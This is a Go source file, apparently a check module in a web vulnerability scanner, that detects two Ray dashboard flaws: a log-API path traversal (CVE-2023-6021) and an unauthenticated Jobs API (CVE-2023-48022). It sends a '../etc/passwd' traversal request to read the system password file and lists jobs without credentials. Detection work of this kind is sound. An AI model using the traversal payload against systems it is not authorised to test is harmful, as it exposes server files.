package apps

import (
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Ray{}) }

const (
	ruleRayLogs = "app.ray.cve-2023-6021"
	ruleRayJobs = "app.ray.cve-2023-48022"
)

// rayPasswd is /etc/passwd's root line, after the stream's status byte
// (1) the log API puts before the first line.
var rayPasswd = regexp.MustCompile(`(?m)^1?(root:[^:\n]*:0:0:[^\n]*)$`)

// Ray checks the Ray dashboard for CVE-2023-6021 (before 2.8.1): its log
// API reads a file by a name relative to the node's log directory, with
// ../ allowed, for anyone (the dashboard has no authentication), so any
// file the Ray user can read is served.
//
// On a Ray dashboard (its title), it reads the cluster summary for a
// node's address (the log API needs one), then asks that node's log for
// ../../../../../../../../etc/passwd: the file's first line served is the
// finding. 2.8.1 refuses names outside the log directory.
//
// And for CVE-2023-48022 ("ShadowRay", every release; Ray holds that the
// dashboard isn't meant to be reachable): its Jobs API submits jobs, code
// run on the cluster, for anyone. It lists /api/jobs/ without
// credentials: a list answered is the finding; nothing is submitted.
//
// GET requests only. The dashboard's other CVEs of the same release are found by the
// generic checks: the CPU profiler's format reaches a shell
// (CVE-2023-6019, inject.cmdi through the product's endpoints) and its
// static files follow ../ (CVE-2023-6020, http.static-traversal).
type Ray struct{}

func (Ray) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.ray",
		Name: "Ray dashboard log file read (CVE-2023-6021)",
		Description: "On a Ray dashboard, asks a node's log API for ../../etc/passwd: the file served means anyone reads " +
			"the server's files; and lists the Jobs API's jobs without credentials (anyone submits code). GET requests only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "ray", "python", "path-traversal"},
		Rules:         []string{ruleRayLogs, ruleRayJobs},
	}
}

func (Ray) Run(ctx context.Context, env *engine.Env) error {
	home, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/"}).String())
	if err != nil || !strings.Contains(string(home.Body), "<title>Ray Dashboard</title>") {
		return nil
	}
	rayJobs(ctx, env)
	nodes, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/nodes", RawQuery: "view=summary"}).String())
	if err != nil || nodes.Response.StatusCode != http.StatusOK {
		return nil
	}
	var summary struct {
		Data struct {
			Summary []struct {
				Raylet struct {
					Address string `json:"nodeManagerAddress"`
				} `json:"raylet"`
			} `json:"summary"`
		} `json:"data"`
	}
	if json.Unmarshal(nodes.Body, &summary) != nil || len(summary.Data.Summary) == 0 || summary.Data.Summary[0].Raylet.Address == "" {
		return nil
	}
	ip := summary.Data.Summary[0].Raylet.Address
	const name = "../../../../../../../../etc/passwd"
	q := url.Values{"node_ip": {ip}, "filename": {name}, "lines": {"100"}} // the last lines: enough for root's
	probe := env.Target.ResolveReference(&url.URL{Path: "/api/v0/logs/file", RawQuery: q.Encode()}).String()
	ex, err := env.HTTP.Get(ctx, probe)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return nil
	}
	m := rayPasswd.FindSubmatch(ex.Body)
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "filename=" + name
	ev.Highlight = string(m[1])
	ev.Related = append(ev.Related, nodes.Exchange("The cluster summary, naming the node"))
	ev.Data = map[string]string{"node_ip": ip,
		"shown": "the log API served /etc/passwd for the file name " + name + ", without credentials"}
	env.Emit(finding.Finding{RuleID: ruleRayLogs, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: probe, Method: http.MethodGet, Parameter: "filename", ParameterIn: "query"},
		Evidence: ev})
	return nil
}

// rayJobs lists the Jobs API's jobs without credentials (CVE-2023-48022).
func rayJobs(ctx context.Context, env *engine.Env) {
	jobs := env.Target.ResolveReference(&url.URL{Path: "/api/jobs/"}).String()
	ex, err := env.HTTP.Get(ctx, jobs)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return
	}
	var list []json.RawMessage
	if json.Unmarshal(ex.Body, &list) != nil {
		return
	}
	n := strconv.Itoa(len(list))
	ev := ex.Evidence()
	ev.Data = map[string]string{"jobs": n,
		"shown": "the Jobs API listed the cluster's jobs (" + n + ") without credentials: the same API submits jobs, " +
			"code run on the cluster, for anyone"}
	env.Emit(finding.Finding{RuleID: ruleRayJobs, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: jobs, Method: http.MethodGet}, Evidence: ev})
}
